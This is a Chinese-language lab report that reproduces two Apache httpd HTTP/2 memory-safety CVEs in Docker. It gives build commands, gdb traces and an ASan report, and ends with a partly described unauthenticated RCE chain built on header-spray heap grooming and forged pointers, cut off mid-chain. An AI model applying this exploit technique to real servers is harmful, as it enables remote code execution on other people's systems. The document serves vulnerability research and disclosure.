# Apache httpd CVE-2026-137827 / CVE-2026-130807 Docker 复现实验室

> 说明：本文件是原始 lab 的完整实验记录，路径（`client/`、`tools/`、`run/`、
> `lab/` 等）相对当时的 `lab/` 目录，保留作历史参考。最终可运行的 PoC 在仓库
> 根目录的 `poc/`，关键证据在 `evidence/`，分析总结在 `blog.md`。

本地 Docker 构建 **Apache httpd 2.4.71（漏洞版）** 与 **2.4.72（修复版）**，
复现 2026-12-09 发布的两个 HTTP/2 相关漏洞：

| CVE | 类型 | 组件 | 根因 |
|---|---|---|---|
| CVE-2026-137827 | critical / 堆破坏（可能 RCE） | mod_http2 | HTTP/2 stream 的反向 DNS 查询并发使用**主连接 pool** |
| CVE-2026-130807 | important / UAF（可能 RCE） | mod_ssl | HTTP/2 连接关闭时过早 `SSL_free()`，与请求 worker 线程竞争 |

修复 commit / diff 分析见 [`../analysis/commit-diff.md`](../analysis/commit-diff.md)，
复现证据见 [`evidence/`](evidence/)。

> 复现状态：两个 CVE 的崩溃 / 内存破坏 / ASan UAF 均已复现；但截至本报告，
> **未在本实验环境达成未授权 RCE**，原因与排除过程见
> [“未授权 RCE 推进结论”](#未授权-rce-推进结论负结果)。

> 仅用于本地授权的安全研究；所有客户端仅访问容器内 127.0.0.1。

## 目录

```
lab/
├── Dockerfile                       # 2.4.71 / 2.4.72：ASan + plain 构建
├── Dockerfile.openssl-asan          # 2.4.71 + ASan 插桩 OpenSSL（直接检测 UAF）
├── entrypoint.sh                    # 启动 prefix；配置长主机名；可选 DNS 时序放大器
├── config/httpd.conf                # h2c:8080 (/dns 需反向 DNS) + TLS/h2:8443
├── cgi-bin/slow.cgi                 # 慢请求
├── client/h2_dns_race.py            # CVE-2026-137827 客户端（topup/churn/kill）
├── client/h2_tls_uaf.py             # CVE-2026-130807 客户端
├── client/sni_uaf_probe.py          # 130807：SSL_get_servername 窗口探测
├── tools/getnameinfo_sync.c         # getnameinfo 返回对齐 tick（LD_PRELOAD）
├── tools/ssl_sni_sync.c             # 130807：park 持有 SSL* 的 worker 并记录 SSL_free
├── tools/apr_alog_patch.py          # APR 分配日志（pool create/clear/destroy + tag hash）
├── tools/analyze_lifetime.py        # 生命周期校验的 pool 重叠分析
├── tools/analyze_dns_direction.py   # DNS 串方向（危险/安全）分析
├── tools/analyze_burst.py           # burst 几何与同 pool 交叉对象检查
├── tools/analyze_kill.py            # 强制关闭实验的跨对象重叠检测
├── tools/analyze_shutdown.py        # gdb：shutdown 时检查持有 SSL* 的 worker + ASan shadow
├── tools/analyze_hook_shutdown.py   # gdb：park worker 在 ssl_hook_Fixup 后分析
├── tools/fixed_control.py           # gdb：2.4.72 对照（shutdown 不释放 SSL*）
├── tools/find_uaf_hold*.sh          # gdb 搜索脚本
├── tools/run_ssl_uaf_osslasan.sh    # ASan-OpenSSL 检测脚本
├── tools/search_uaf_osslasan.sh     # 多时序 ASan-OpenSSL 搜索
└── evidence/                        # 复现证据（gdb 输出、对照结果、ASan 报告）
```

## 构建

```bash
cd lab
docker build -t httpd-cve-lab:2.4.71-2.4.72 .
docker build -f Dockerfile.openssl-asan -t httpd-cve-lab:ossl-asan .
```

- `/opt/httpd-2.4.71`、`/opt/httpd-2.4.72`：ASan 构建（`-no-pie` 规避
  `vm.mmap_rnd_bits=32` 下 ASan 启动崩溃）；
- `/opt/httpd-2.4.71-plain`、`/opt/httpd-2.4.72-plain`：普通构建（Valgrind 用）；
- `/opt/httpd-2.4.71-osslasan`：httpd 与 OpenSSL 3.0.22 均 ASan 插桩，
  `RUNPATH=/opt/openssl-asan/lib`（不要全局设置 `LD_LIBRARY_PATH`，否则客户端
  也会加载插桩 OpenSSL 并触发 ASan 运行时顺序错误）。

## 启动（主实验室）

```bash
cd lab
mkdir -p run/vuln/{httpd-logs,asan} run/fixed/{httpd-logs,asan}
chmod -R 1777 run

docker run -d --name httpd-vuln --ulimit nofile=1048576:1048576 \
  -e HTTPD_PREFIX=/opt/httpd-2.4.71 -e SYNC_GETNAMEINFO=1 \
  -v "$PWD/run/vuln/httpd-logs:/opt/httpd-2.4.71/logs" \
  -v "$PWD/run/vuln/asan:/tmp/asan" \
  -p 127.0.0.1:18080:8080 -p 127.0.0.1:18443:8443 \
  httpd-cve-lab:2.4.71-2.4.72

docker run -d --name httpd-fixed --ulimit nofile=1048576:1048576 \
  -e HTTPD_PREFIX=/opt/httpd-2.4.72 -e SYNC_GETNAMEINFO=1 \
  -v "$PWD/run/fixed/httpd-logs:/opt/httpd-2.4.72/logs" \
  -v "$PWD/run/fixed/asan:/tmp/asan" \
  -p 127.0.0.1:28080:8080 -p 127.0.0.1:28443:8443 \
  httpd-cve-lab:2.4.71-2.4.72
```

`entrypoint.sh` 将 `/etc/hosts` 中 127.0.0.1 的规范名改写为 200 字符的
`dnsaaa...a.lab`，与 `Require host` 匹配；`SYNC_GETNAMEINFO=1` 加载
`getnameinfo_sync.so`，把成功的 `getnameinfo()` 返回对齐到 20ms tick，放大
CVE-2026-137827 的 pool 竞争窗口（不改变解析结果）。

## CVE-2026-137827 复现

```bash
docker exec httpd-vuln curl -s -o /dev/null -w '%{http_code}\n' \
  --http2-prior-knowledge http://127.0.0.1:8080/dns      # 200

docker exec httpd-vuln python3 /opt/lab-client/h2_dns_race.py \
  --host 127.0.0.1 --port 8080 --path /dns --mode churn \
  --streams 300 --connections 6 --batch-wait 2 --duration 120
```

观察：

- 漏洞版：子进程反复 `SIGSEGV`，`run/vuln/httpd-logs/error_log` 出现
  `AH00051: child pid ... exit signal Segmentation fault (11)`；
  gdb 下崩溃在 `apr_pool_clear()`（MPM 回收连接 transaction pool），同时多个
  h2 worker 处于 `getaddrinfo -> ap_get_remote_host` 路径
  （`evidence/dns_race_gdb_backtrace.txt`）。
- 修复版：相同负载 0 崩溃（124,428 请求，0 连接失败）；
  漏洞版同负载 70 秒 58 次 SIGSEGV（`evidence/dns_race_2.4.71_crashes.txt`）。

## CVE-2026-130807 复现

### 1) gdb 证明 shutdown 时 SSL* 被释放而 worker 仍持有

```bash
# 2.4.71
docker run -d --name httpd-gdb --ulimit nofile=1048576:1048576 \
  -v /tmp/gdb_shutdown_cmds:/tmp/gdb_shutdown_cmds:ro \
  -v "$PWD/tools:/tmp/tools:ro" -v "$PWD/client:/opt/lab-client:ro" \
  --entrypoint /bin/bash httpd-cve-lab:2.4.71-2.4.72 -c \
  'exec gdb -q -batch -x /tmp/gdb_shutdown_cmds --args \
     /opt/httpd-2.4.71/bin/httpd -X -d /opt/httpd-2.4.71 \
     -f /etc/httpd/httpd.conf -DFOREGROUND > /tmp/gdb.out 2>&1'

docker exec httpd-gdb python3 /opt/lab-client/h2_tls_uaf.py \
  --host 127.0.0.1 --port 8443 --mode burst --burst 500 \
  --drip-ms 20 --drip-chunk 6 --error-at 1.0
```

`/tmp/gdb_shutdown_cmds`：

```
set pagination off
set confirm off
set breakpoint pending on
handle SIGPIPE nostop noprint pass
catch load mod_ssl
run
break ssl_filter_io_shutdown
delete 1
continue
source /tmp/tools/analyze_shutdown.py
detach
quit
```

结果（`evidence/ssl_uaf_gdb_same_pointer_2.4.71.txt` 等）：

- worker 停在 `ssl_hook_Fixup`，`ssl` 局部量 = `filter_ctx->pssl`
  （`0x624000252100`）；
- `finish` 执行 `SSL_free()` 后 ASan shadow byte = `0xfd`（对象已释放）；
- 2.4.72 对照（`tools/fixed_control.py`）：同一断点/指针，函数返回后
  shadow = `0x00`（未释放，延迟到 pool cleanup）。

### 2) ASan 插桩 OpenSSL 直接检测 UAF

`Dockerfile.openssl-asan` 构建的 httpd 2.4.71 与 OpenSSL 3.0.22 均带 ASan
插桩（`RUNPATH=/opt/openssl-asan/lib`；运行时用 `-e LD_LIBRARY_PATH=` 避免
客户端也加载插桩库）。

为消除微秒级调度窗口的不确定性，`tools/manual_shutdown_uaf.py` 在 gdb 中：

1. 让 worker 停在 `ssl_hook_fixup` 中（已执行 `ssl = sslconn->ssl`）；
2. 由该请求的 `r->connection->master` 遍历真实连接的 SSL filter 链，找到
   `ssl_filter_ctx_t`（其 `pssl` 与 worker 的 `ssl` 相同）；
3. 调用**真实的** `ssl_filter_io_shutdown(filter_ctx, c1, 0)`
   （`ssl_engine_io.c`，与客户端 TLS 错误触发的函数完全相同），其中执行
   `SSL_free()`；
4. 让 worker 继续执行 `ssl_hook_fixup`。

结果（`evidence/ssl_uaf_asan_report_full.txt`）：

```
==25==ERROR: AddressSanitizer: heap-use-after-free on address 0x624000252130
READ of size 8 thread T4
    #0 SSL_get_servername            libssl ssl_lib.c:2827
    #1 ssl_hook_Fixup                ssl_engine_kernel.c:1378
    ... h2_c2_process -> slot_run
freed by thread T4 here:
    #2 SSL_free                      ssl_lib.c:1270
    #3 ssl_filter_io_shutdown        ssl_engine_io.c:1162
0x624000252130 is located 48 bytes inside of 7608-byte region
[0x624000252100, 0x624000253eb8)
```

即 h2 worker 在 `ssl_hook_fixup` 中以 `SSL_get_servername()` 读取已释放的
SSL*。报告中 `ssl_filter_io_shutdown` 的调用者显示为 gdb 注入帧——该释放由
调试器确定性触发；同一函数由客户端坏 MAC 记录自然触发并进入的证明见
`evidence/ssl_uaf_workers_in_fixup_summary.txt` 与
`evidence/ssl_uaf_gdb_same_pointer_2.4.71.txt`。

备选脚本（自然并发下反复扫描）：`tools/run_ssl_uaf_osslasan.sh`、
`tools/search_uaf_osslasan.sh`、`tools/multishot_holder.sh`。

## 未授权 RCE 推进结论（负结果）

结论先行：**未达成未授权 RCE**。在本实验环境中，两个 CVE 均可稳定复现为
内存破坏 / 拒绝服务，但没有找到可将攻击者数据转化为可控指针或可控释放的
原语。以下是排除过程与证据。

### CVE-2026-137827

1. **竞争原语已证实**。插桩 APR（`tools/apr_alog_patch.py`）记录每次
   `apr_palloc`、pool create/clear/destroy、线程、CLOCK_MONOTONIC 时间与
   pool tag 哈希。反向 DNS 串为 201 字节，位于事件 MPM 的
   `"transaction"` 主连接 pool（tag hash `0xad61c4e319d38ef5`），由
   `apr_getnameinfo -> apr_pstrdup` 写入；`getnameinfo_sync.so` 把同一连接
   的 40–66 个 worker 的 `pstrdup` 对齐到 tick，形成并发 burst。多次运行中
   观察到真正的双分配：两个 201 字节串起始地址完全相同（`start_off=0x0`）、
   整段重叠，时间相差几十到几百 ns。
2. **但无法升级为对象覆写**：
   - 同一连接上所有竞争写者解析的是同一个客户端 IP 的同一个 PTR 名，长度
     相同、内容相同且不含 NUL；双分配只能得到内容完全相同的重复串。
   - 该 pool 在 burst 之前只有连接建立对象（conn_rec、conn_config、
     filters、brigade、h2 conn ctx），burst 之后只有连接 teardown 对象；
     burst 期间没有其它大小/内容的分配进入该 pool。
   - 连接 teardown 被 in-flight HTTP/2 请求**闸住**。使用 100 ms tick 并把
     协议级 abort（长度错误的 PING 帧）提前 15 ms 注入，池 clear 仍发生在
     字符串 burst 之后：字符串到下一次 clear 的最小间隔 0.925 ms，上一次
     clear 到字符串的最小间隔 85.652 ms；所有运行中正确的
     （同 pool、时间排序、不同线程）跨对象重叠数为 **0**。
   - 因此“teardown 清空 pool 后，stale worker 再 `pstrdup` 进被复用的新连接
     pool”这一路径在本配置下不可达；唯一的重叠是同内容 DNS 串自身。
3. 结果：漏洞版可稳定触发 `SIGSEGV`（70 s/58 次），修复版 0 次，但属于
   DoS / 内存破坏，未证实 RCE。证据：
   `evidence/dns_race_teardown_ordering.txt`、`evidence/dns_race_*.txt`。

### CVE-2026-130807

1. **UAF 本身已确定性复现**：gdb 在 worker 停在 `ssl_hook_Fixup`（已取得
   `ssl = sslconn->ssl`）时调用真实的 `ssl_filter_io_shutdown()`，再由 worker
   继续执行 `SSL_get_servername()`，ASan 报 7608 字节 SSL 的
   heap-use-after-free（`evidence/ssl_uaf_asan_report_full.txt`）。
2. **但自然触发窗口无法放大**：
   - 先用 DNS 同步 shim 把 worker 停在 `getnameinfo`（fixup 之前），再发送
     坏 MAC TLS 记录/关闭连接：worker 恢复后取到的是 NULL——
     `ssl_filter_io_shutdown()` 已把 `sslconn->ssl` 与 `filter_ctx->pssl`
     置空，sni 探针无 UAF。
   - 改为在 `SSL_get_servername` 上插桩（worker 已经持有 raw `SSL*`，park
     400 ms 再调用真实函数），并分别尝试坏 TLS 记录、立即关闭客户端、
     RST_STREAM 取消流。事件日志显示 `SSL_free` 总是在 worker 的两次被 park
     调用**结束之后**才发生（例如 gss-enter 后约 834 ms 才 free），即
     teardown 同样等待 in-flight 请求完成。
   - 真实的 UAF 窗口是 `ssl = sslconn->ssl` 到 SSL 调用之间的数条指令；在
     本环境中无法用客户端时序把释放移入该窗口，只能由调试器强制乱序释放。
   证据：`evidence/ssl_uaf_teardown_gating.txt`、
   `evidence/ssl_free_gated_after_parked_getnameinfo.log`。

### 补充验证：MPM / 配置能否绕过 SSL_free 闸门（130807）

按“换用 prefork/worker MPM 或调整配置，使 SSL_free 先于 ssl_hook_Fixup”
的方向做了实证与代码核验，结果为**否**：

- 用 `--enable-mpms-shared=all` 重建插桩 httpd，在 **worker MPM** 下重复
  SSL_get_servername 插桩实验：worker 持 raw `SSL*` park 400 ms，事件日志仍是
  `gss-enter → gss-exit → gss-exit → free`，`SSL_free` 发生在两次 parked 调用
  之后（`evidence/ssl_free_gating_worker_mpm.log`）。
- **prefork MPM** 下 mod_http2 不提供 ALPN h2，TLS 客户端握手直接
  `BAD_EXTENSION`，secondary-connection/fixup 路径不存在，该变体不适用。
- 代码原因与 MPM 无关：`h2_session_pre_close → session_cleanup →
  h2_mplx_c1_destroy` 会先等 `m->shold` 清空，再调用
  `h2_workers_join()`；后者在 `prod->conns_active > 0` 时等待
  （`h2_workers.c:594-614`），而 `conns_active` 只在 `h2_c2_process()`
  返回后才递减（`h2_workers.c:299-306`，`ssl_hook_Fixup` 在其中执行）。
  已建立连接的 SSL_free 只出现在 output filter 的 EOC 或连接 pool cleanup，
  都在该 pre_close/teardown 之后。完整记录见
  `evidence/ssl_free_gating_mpm_verification.txt`。

### 补充审计：memnode 双用与跨对象覆盖（137827）

插桩数据中曾出现最高约 10,169,976 个“不同 pool、同一 memnode、地址重叠”的
分配对，以及按 clear/destroy **入口时间**判断出的 2,739,581 条“stale”分配。
经核验这两组数字都是分析口径造成的假象：

- kind6/kind7 记录的是 `apr_pool_clear/destroy` 的入口；destroy 清理阶段内的
  分配仍属于存活 pool，不是 UAF。
- pool 地址在同一节点上被反复重建，跨 incarnation 的地址重叠是顺序复用。

改用与 destroy 时长无关的判据：对每个 `(pid, memnode)` 按 pool incarnation
计算 claim（该 incarnation 在节点内的首次分配）与 last（末次分配）；只有
`last_A > claim_B`（B 已占用节点后 A 仍在其中分配）才算真正的双用。结果：
10 秒 churn 数据（4,252,003 次 palloc、99,771 次 pool create）中仅 49 次，
全部是 pid 1 的 `pconf` pool、8 字节分配，且与 B 的地址重叠数为 **0**；
transaction pool 与反向 DNS 串均未涉及。定向扫描也没有发现“DNS 串覆盖
另一 pool 存活对象”或“事务 pool 的 conn_rec/filter/cleanup_t 被外部 pool
覆盖”的情形。见 `evidence/node_double_use_audit.txt`。

### 补充核查：SUSPENDED 请求绕过 h2_workers_join（新发现，非 SSL* 先释放）

按“不经过 h2_workers_join 的异步/SUSPENDED 路径”继续核查，确认该路径**存在**，
但它给出的不是 130807 所需的“SSL_free 先于 ssl_hook_Fixup”：

- `SUSPENDED` 请求会让 `ap_process_async_request()` 提前返回，
  `h2_c2_process()` 随之返回，`conns_active` 递减，`h2_workers_join()` 不再等待
  该请求；随后 mplx/transit/c2/request pool 树（以及主连接 pool 和 SSL）可以
  在模块仍持有 `request_rec` 时被销毁。
- 本 build 没有可 suspend 客户端请求的 stock 模块（mod_lua/mod_serf 未编译），
  因此用探针模块 `tools/mod_susp.c` 验证：handler 返回 `SUSPENDED`，2 秒后
  调用 `ap_process_request_after_handler(r)`。客户端发 TLS+h2 `GET /susp`
  后立即关闭连接。日志（`evidence/suspended_request_bypass_error_log.txt`）：

  ```
  susp: handler SUSPENDED r=... pool=... conn=...
  [ssl:info] SSL input filter read failed (client reset)
  susp: resuming r=... pool=(nil) conn=(nil)
  [core:notice] child pid 10 exit signal Segmentation Fault (11)
  ```

  即请求 pool 已被回收/复用，恢复后的 core/log 路径在已释放内存上崩溃。
- 该 UAF 属于 APR 层（APR allocator 的 free list 保留节点，未立即 `free()`，
  所以 ASan shadow 不 poison，没有 ASan 报告），表现为子进程 SIGSEGV/DoS。
- 与 130807 的关系：fixup（含 `ssl_hook_Fixup`）在 handler 之前已经执行，所以
  这不是“worker 持 `SSL*` 时被释放”的窗口；恢复后的 access-log SSL 变量路径
  本应在已释放连接/SSL 上做 `ssl_var_lookup`，但本次请求内存已被清零，未得到
  可控的 SSL 指针解引用。

结论：异步/SUSPENDED 路径确实绕过了 `h2_workers_join`，但它是一个新的
request-pool/连接 UAF（DoS），不是可控的 SSL* 先释放窗口；要把它推进到 RCE，
还需要 stock 的 suspend 模块（如 mod_lua）并解决已被释放 APR 节点的堆整形/
可控字节问题。详见 `evidence/suspended_request_bypass.txt`。

**stock 模块远程可达性（已确认）**：mod_lua 在 2.4.71 中不会 suspend 客户端
请求（协程只用于 filter），但 httpd 源码自带的 `modules/test/mod_dialup.c`
就是一个 stock suspend 模块：handler 返回 `SUSPENDED`，用
`ap_mpm_register_timed_callback()` 恢复。构建 mod_dialup 并配置
`ModemStandard V.21` 后，未认证的 TLS+h2 `GET /slow.txt` + 客户端断开即可
远程触发：连接建立 → reset → 无 access-log 记录 → 约 6 s 后子进程 SIGSEGV；
gdb 栈为 `dialup_callback:109 apr_thread_mutex_lock(db->r->invoke_mtx)` ←
`worker_thread`。证据：`evidence/dialup_stock_remote_uaf.txt`、
`evidence/dialup_suspended_gdb_backtrace.txt`。

**可控复用尝试（负）**：在该 UAF 上做了 ~8 KB 攻击者 DATA 的 reclaim 实验
（预开喷连接/二次 dialup 请求保持 body 不读），在 `dialup_callback` 断点 dump
baton 内存：一次为 unmapped，一次被新 APR pool 复用（程序指针/access-log
文本），攻击者 tag 计数为 0。该 build 的 APR pool 节点是 mmap 分配，销毁后
munmap，后续 APR pool 可按相同大小复用地址（内容是程序数据）；攻击者的 h2
DATA bucket 在 glibc/apr_bucket_alloc 堆，不会回收该 mmap 节点；能进入 APR
pool 的攻击者文本（URI/header）无 NUL，无法伪造 fake db/request_rec/filter
链所需指针。因此该 UAF 目前只到 DoS/内存破坏，未形成可控 RCE 原语。

后续用 alog 插桩 + probe 模块（打印 baton/pool 地址）追踪到更精确的阻断点：
受害者 request pool 的 memnode（baton 位于 node+0x650）在 handler 返回后
~0.49 ms 即被销毁，但仍留在该主连接的**私有 mplx allocator** free list 中；
攻击者 h2 DATA bucket 的 8 KB 节点来自另一个 allocator（allocator/pool
`0x7fff50002c50`，节点 `0x7fffdc…`），两个 allocator 域不相通，reclaim 不会
发生。该节点要到 session teardown（~1 s）销毁 allocator owner 后才回归
OS/heap，而 teardown 先在 `h2_bucket_beam.c:539` 断言
`"beam->pool" failed` 崩溃。结论：简单 bucket reclaim 不可行；下一步需要
同 mplx allocator 域的可控分配、或不同 allocator 配置/build 使节点进入共享
堆，且需先绕过 teardown 的 beam UAF 崩溃。

**同连接跨请求回收（成功）**：同一 h2 主连接上的第二个请求（stream 3，
6000 字节 `x-pad` header）的 request pool 从**同一私有 mplx allocator**
复用了第一个被 suspend 请求释放的 memnode；header 值字符串从 node+0x28
开始，正好覆盖 node+0x650 处的 `dialup_baton_t`。gdb 在第一个
`dialup_callback` 处 dump 到 baton 区域全为 `GROOMZZZ`
（`0x5a5a5a4d4f4f5247`，709 次），即**攻击者字节已落在 baton 字段上**。
剩余问题是 HTTP header charset（无 NUL/CTL）下的指针伪造：完整 6000 字节
覆盖使 `db->r` 成为非 canonical ASCII；需要部分覆盖/NUL 终止符技巧、或让
baton 对齐到程序初始化指针。证据与 client
（`client/dialup_sameconn_probe.py`）见 `evidence/dialup_stock_remote_uaf.txt`。

**部分覆盖伪造（进展）**：x-pad 长度取 `0x628+Δ`，其 NUL 终止符落在
`baton+Δ`。已验证 `xpad='A'*0x630 + <6 字节>` 时 baton 为
`r=0x00005555555f80e8`（canonical；`r+0x1d0` 正好是 pconf allocator 的
mutex 字段，值 `0x5555555f8410`）。gdb 扫描 0x5555 可写堆找到空 brigade 的
self-ring（如 `bb=0x5555555f8360`，ring `0x5555555f8370`），
`APR_BRIGADE_EMPTY(bb)` 为真时 `dialup_send_pulse()` 直接返回 DONE。
Host 原始字节在 baton+0x18 保留大小写（`LaB.LoCaL` 实验），因此 6 字节
`:authority` 可携带 bb 指针；已在 TLS vhost 加入二进制 `ServerAlias`
（`60 83 5f 55 55 55`）使该值仍映射到 lab vhost。
当前阻断：6 字节 Host 使序列化 header block 短 3 字节，x-pad 不再触发
victim memnode（9 字节 Host/ypad 1000 可回收；6 字节 Host 在 ypad
984–1016 均不行，尽管 `/index.html` 仍返回 200）。下一步：扫描
path/UA/ypad 的总 header 布局恢复触发，然后观察回调是否通过 mutex lock 并
进入 `dialup_send_pulse`/`ap_finalize_request_protocol`。client 为
`client/dialup_mutex_bb_probe.py`。

### 继续推进所需条件

要把这两个漏洞推进到 RCE，至少需要以下之一：

- 一个不受 in-flight 请求闸门约束的 `SSL_free` / pool clear 路径。已核验
  worker MPM 与 prefork 均不能绕过（见上）；还需要不同模块组合或生产环境中
  不受 `h2_workers_join` 约束的异步处理路径；
- 或一个能向共享 transaction pool 注入**含 NUL 的任意字节**并命中
  `cleanup_t` / 函数指针的额外原语（当前 DNS 串为 NUL 结尾的纯文本），并且
  该原语不依赖已被否定的 memnode 双用。

在获得这样的原语之前，本实验室对两个 CVE 的结论是：**未授权内存破坏 /
DoS，RCE 未证实**。

## 备注

- ASan `log_path` 是**文件名前缀**：主镜像使用 `/tmp/asan/asan`，报告落在
  `run/*/asan/asan.<pid>`。
- 高熵 ASLR（`vm.mmap_rnd_bits=32`）会让 PIE 版 ASan 启动随机崩溃，因此 ASan
  构建统一使用 `-no-pie`。
- `-e LD_LIBRARY_PATH=` 仅在运行 ASan-OpenSSL 时用于避免客户端加载插桩库；
  httpd/mod_ssl 通过 RUNPATH 找到 `/opt/openssl-asan/lib`。
- 复现 130807 需要真实 TLS 客户端证书（镜像内 `/etc/httpd/tls/client.crt`、
  `client.key`，CA 为 `/etc/httpd/tls/ca.crt`）。

## 2026-12-11 更新：6 字节 Host 触发恢复、mutex lock 与 ap_finalize 已达成

上一节的“6 字节 Host 不再触发”结论已被推翻：真正拒绝二进制 Host 的不是
`strict_hostname_check`，而是 **nghttp2 对 `:authority` 的 RFC 3986 校验**
（`h2_auth_probe.py`：0x60/0x83/0x01/0x7f 均 `PROTOCOL_ERROR`；
`HttpProtocolOptions Unsafe` 也无效）。0x55（'U'）和 0x5f（'_'）在允许集合
内，因此在 0x5555 堆中找到了 6 字节全合法的空 brigade：

- `APR_BRIGADE_EMPTY` 实际比较 `*(bb+8) == bb+8`（gdb 实测：空 tmpbb
  `EMPTY_at_+8=1`、`EMPTY_at_+0x10=0`）；自环地址 a 对应的 brigade 是 `a-8`
  （此前 `a-0x10` 的结论有误）。
- 按 RFC 3986 authority 字符集扫描得到 12 个候选，取
  `bb=0x555555703038`（字节 `38 30 70 55 55 55`，即 ":authority: 80pUUU"，
  ring a=0x555555703040）。`:authority` 值必须是 6 字节 + NUL，才能让
  baton+0x18 的 8 字节指针高字节为 0。

用该 authority + ypad 1000 重跑 `client/dialup_mutex_bb_probe.py
--mode mutex-bb`，gdb 时间线为：

```
FORGED-CB ... bps=0x4141414141414141
    r=0x5555555f80e8 invoke_mtx=0x5555555f8410 bb=0x555555703038
SEND-PULSE ... r=0x5555555f80e8 bb=0x555555703038
EMPTY-BRIGADE bb_next=0x555555703040 bb_self=0x555555703040 match=1
FINALIZE-FORGED r=0x5555555f80e8
#0 ap_finalize_request_protocol (r=0x5555555f80e8) at protocol.c:1724
#1 dialup_callback (baton=0x7fffe005a350) at mod_dialup_probe.c:121
```

即回调已通过 `apr_thread_mutex_lock(db->r->invoke_mtx)`（pconf allocator
mutex，allocator+0x18），`dialup_send_pulse` 走空 brigade 的 DONE 分支，并把
伪造 r 送入 `ap_finalize_request_protocol`。之后在
`end_output_stream -> apr_brigade_create(r->pool=0x5555556d4830)` 崩溃，说明
下一阶段瓶颈是伪造 request_rec 的字段内容，而不是锁/brigade。

### RCE 推进的新基座与当前阻断

- 假 r 的字段（gdb 原始读取）：pool=0x5555556d4830（非 pool，allocator/active
  均为 0）、conn=0x555555668aa0（非 conn_rec）、eos_sent=0、output_filters=0、
  status=0x556e6f30；pconf 堆中只扫描到 1 个 pool 像样的候选
  `r=0x555555769640`，但 conn 不成立。
- **0x7f 硬阻断**：h2 任意 header value 含 0x7f 即 `PROTOCOL_ERROR`；严格
  HTTP/1.1 对 0x7f 返回 400（0x80/长值可过）；只有
  `HttpProtocolOptions Unsafe` 的 HTTP/1.1 才接受 0x7f。因此指向 0x7fff…
  请求/SSL 堆的指针无法经 HTTP 头注入。
- **新基座**：`-e MALLOC_ARENA_MAX=1` 后（非 mmap APR 构建）所有 worker 线程
  共用主 brk arena，请求池、baton 和 header 串全部落到 0x5555…（可编码）。
  无证书场景下该配置仍能到达 FINALIZE-FORGED（`gdb_arena.out`）。
- **可控二进制 blob**：用镜像 CA 签发的极小客户端证书（`client/rcecert/`，
  自定义非 critical 扩展 1.3.6.1.4.1.99999.1 = 原始 OCTET STRING）可携带
  含 0x7f/NUL 的任意字节；MALLOC_ARENA_MAX=1 下 blob 位于 0x5555，marker 在
  多次运行中稳定于 `0x5555557dac72` 等 5 处，并在 teardown 回调时仍存在。
  这为伪造 request/pool/cleanup（函数指针可指向 libc/libapr 的 0x7f… 地址）
  提供了可编码、可控的内存源。
- **仍阻断**：证书放在 victim 连接会使请求池布局偏移（alog：baton 在
  node+0x848，x-pad 落到 node+0x4178）；改成“证书连接 A 保持打开、victim
  连接 B 不带证书”可解耦，但回收/回调竞争仍不稳定——gdb 中回调先读到真实
  db，随后 spray 覆盖 baton，锁使用 `db->r=0x4141414141414141`
  （`pthread_mutex_lock(0x4141414141414149)`）崩溃。x-pad 指针能否落在
  baton+8 取决于序列化 spray 复用的是哪个空闲 node，以及该 pool 的分配前沿。

结论：**未授权 RCE 尚未达成**。已达成远程 SUSPENDED UAF、可重复的伪造
request_rec、mutex lock/空 brigade/DONE 路径、以及可编码的任意字节 blob；
待解决的是回收对齐/时序稳定性与基于证书 blob 的伪对象构造。

### 跨连接回收实验（负结果）

`client/dialup_split_conn.py`：victim 连接 V（无证书）挂起 `/slow.txt`，
在 1.05s（首个 timer tick 之后）关闭 V；另一条带客户端证书的连接 S 在
关闭后延迟 0/0.4/0.7s 发送 x-pad/authority spray，期望主 arena 中已 free 的
victim memnode 被 S 的请求池复用，早于 V 的下一 tick 回调。

三条延迟全部失败：V 的下一 tick 回调仍读到**真实** baton（bps=0xc、真实
r/bb），随后在 `send_pulse`/teardown 路径 SIGSEGV/SIGABRT，没有出现伪造
回调。原因：victim request pool 属于 per-connection 的 h2 mplx allocator，
suspended c2 维持 conns_active，teardown 之前不会把 memnode 还给共享
malloc arena；session teardown（pool free + 已排队 spray 的处理）与 1s
timer 回调是串行的，回调常常先于 teardown 完成。因此跨连接复用不可行，
回收必须发生在同一连接的 mplx allocator 内，并与 timer 竞争。

下一步若要继续 RCE，需要解决 h2 session teardown 与 timer 的先后顺序
（例如能让 session 在回调前处理 RST/关闭事件并释放 suspended c2 的路径、
不同 MPM/worker 配置，或换用 cleanup 语义不同的 stock suspend 模块），
或获得一个不依赖 SUSPENDED teardown 的 in-flight free 原语。该状态已被
2026-12-11 的未授权 RCE 结果取代（见下节）。

补充：`--cert-at`（在 victim 挂起期间、关闭前打开带证书连接）在
`config_cert` 和原始 `config_dialup_probe` 下也都测试过；close 后首个回调
看到的是全零 baton（bps=r=fd=bb=0）或真实 baton，随后崩溃，x-pad 仍未在
回调前完成回收。`gdb_arena.out` 中“t0+4 回调看到伪造 baton”的时序在带活
证书连接时不可复现，说明成功与否取决于 h2 teardown/timer 的调度顺序。

## 未授权 RCE 已达成（2026-12-11）

**结果：通过 TLS+h2 的未授权请求，在 httpd 容器内以 www-data 执行了任意
命令。** 证据文件 `evidence/rce_proof.txt`（由 www-data 写入）：

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
Linux ac86bd1fb029 7.0.0-48-generic ... x86_64 GNU/Linux
```

已两次验证：一次在 gdb 下（`run/httpd-nommap/gdb_rce10.out`，baton
r/bb=0x5555557db0f4，链条调用 `do_system("id > /rceproof/proof.txt ...")`，
system 返回后调用 exit），一次为无 gdb 的独立 server（容器
`httpd-rce11`，`setarch -R`，同一配置/env），`/rceproof/proof.txt` 均由
www-data 写出。

### 利用链

1. **触发解耦**：config 中 `H2StreamTimeout 2`。客户端发送 victim
   `/slow.txt` 与 spray 后，在 3s 发送 h2 PING；server 在 2s 左右自行
   reset suspended victim stream（连接保持打开），排队 spray 被处理并回收
   victim 的 request-pool 节点；PING 唤醒连接 worker，使 1s dialup 定时
   回调在连接仍打开时运行，不再与 teardown 竞争。
2. **batoning 伪造**：spray 发送 1000 个唯一 header（`x000..x999`），每个
   value 是 6 字节 payload 指针 `E=0x5555557db0f4`（`f4 b0 7d 55 55 55`），
   mod_http2 把每个 value 复制成 8 字节 slot（指针+NUL+0），value 之间夹
   header name，所以 slot 间隔 16 字节。victim 请求加 3600 字节 `v-pad`，
   把 freed baton 移到 tiled 窗口内，使 baton+8 / baton+0x18 正好落在
   value slot 上：
   `db->r = db->bb = E`，且 `*(E+8)==E+8`。
3. **回调路径**：
   - `apr_thread_mutex_lock(E->invoke_mtx)`：E+0x1d0 写入 pconf allocator
     mutex `0x5555555f8410`；
